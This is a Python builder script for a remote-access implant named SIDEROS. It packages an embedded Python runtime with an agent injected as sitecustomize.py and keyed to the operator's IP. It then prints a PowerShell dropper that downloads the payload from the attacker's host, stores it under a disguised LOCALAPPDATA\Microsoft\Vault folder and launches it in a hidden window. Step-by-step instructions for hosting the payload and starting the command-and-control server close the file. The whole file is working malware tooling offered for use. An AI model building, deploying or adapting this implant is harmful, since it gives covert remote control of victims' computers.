import urllib.request, zipfile, os, shutil, socket, secrets

def get_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip

IP = get_ip()
AES_KEY = secrets.token_bytes(32)
with open("secret.key", "wb") as f:
    f.write(AES_KEY)

PY_URL = "https://www.python.org/ftp/python/3.8.10/python-3.8.10-embed-amd64.zip"

def build():
    if os.path.exists("dist"):
        shutil.rmtree("dist")
    os.makedirs("dist/pkg")

    print("[*] SIDEROS BUILDER v5.2 (AES-256-CBC – pure Python agent)")
    print(f"[*] AES-256 key saved to 'secret.key': {AES_KEY.hex()}")
    print("[*] Agent uses pure-Python AES (no extra packages needed in the embed)")
    print("[*] C2 still needs:  pip install cryptography")

    urllib.request.urlretrieve(PY_URL, "dist/py.zip")
    with zipfile.ZipFile("dist/py.zip", "r") as z:
        z.extractall("dist/pkg")

    with open("sideros_core.py", "r") as f:
        code = f.read()
    code = code.replace("YOUR_KALI_IP", IP)
    code = code.replace(
        'SECRET_KEY = b"SIDEROS_ULTRA_SECURE_2026_V1_KEY"',
        f"SECRET_KEY = {repr(AES_KEY)}"
    )
    with open("dist/pkg/sitecustomize.py", "w") as f:
        f.write(code)

    with open("dist/pkg/python38._pth", "w") as f:
        f.write(".\npython38.zip\nimport site\n")

    shutil.make_archive("dist/sideros_payload", "zip", "dist/pkg")

    dropper = (
        f'$p="$env:LOCALAPPDATA\\Microsoft\\Vault"; '
        f'Stop-Process -Name "python" -ErrorAction SilentlyContinue; '
        f'if(Test-Path $p){{Remove-Item "$p\\*" -Recurse -Force -ErrorAction SilentlyContinue}}; '
        f'if(!(Test-Path $p)){{New-Item -ItemType Directory -Path $p}}; '
        f'Invoke-WebRequest -Uri "http://{IP}/sideros_payload.zip" -OutFile "$p\\d.zip"; '
        f'Expand-Archive -Path "$p\\d.zip" -DestinationPath $p -Force; '
        f'Start-Process -FilePath "$p\\python.exe" -ArgumentList "sitecustomize.py" -WorkingDirectory $p -WindowStyle Hidden; '
        f'Remove-Item "$p\\d.zip"'
    )
    print(f"\n[DROPPER]\n{dropper}\n")
    print("[*] 1. Host dist/sideros_payload.zip on HTTP port 80 (python -m http.server 80)")
    print("[*] 2. Start C2:  python3 sideros_c2.py   (listens on 443 – may need sudo)")
    print("[*] 3. Run the dropper on the target")
    print("[*] 4. You should see a New Agent Check-in within ~10 seconds")

if __name__ == "__main__":
    build()
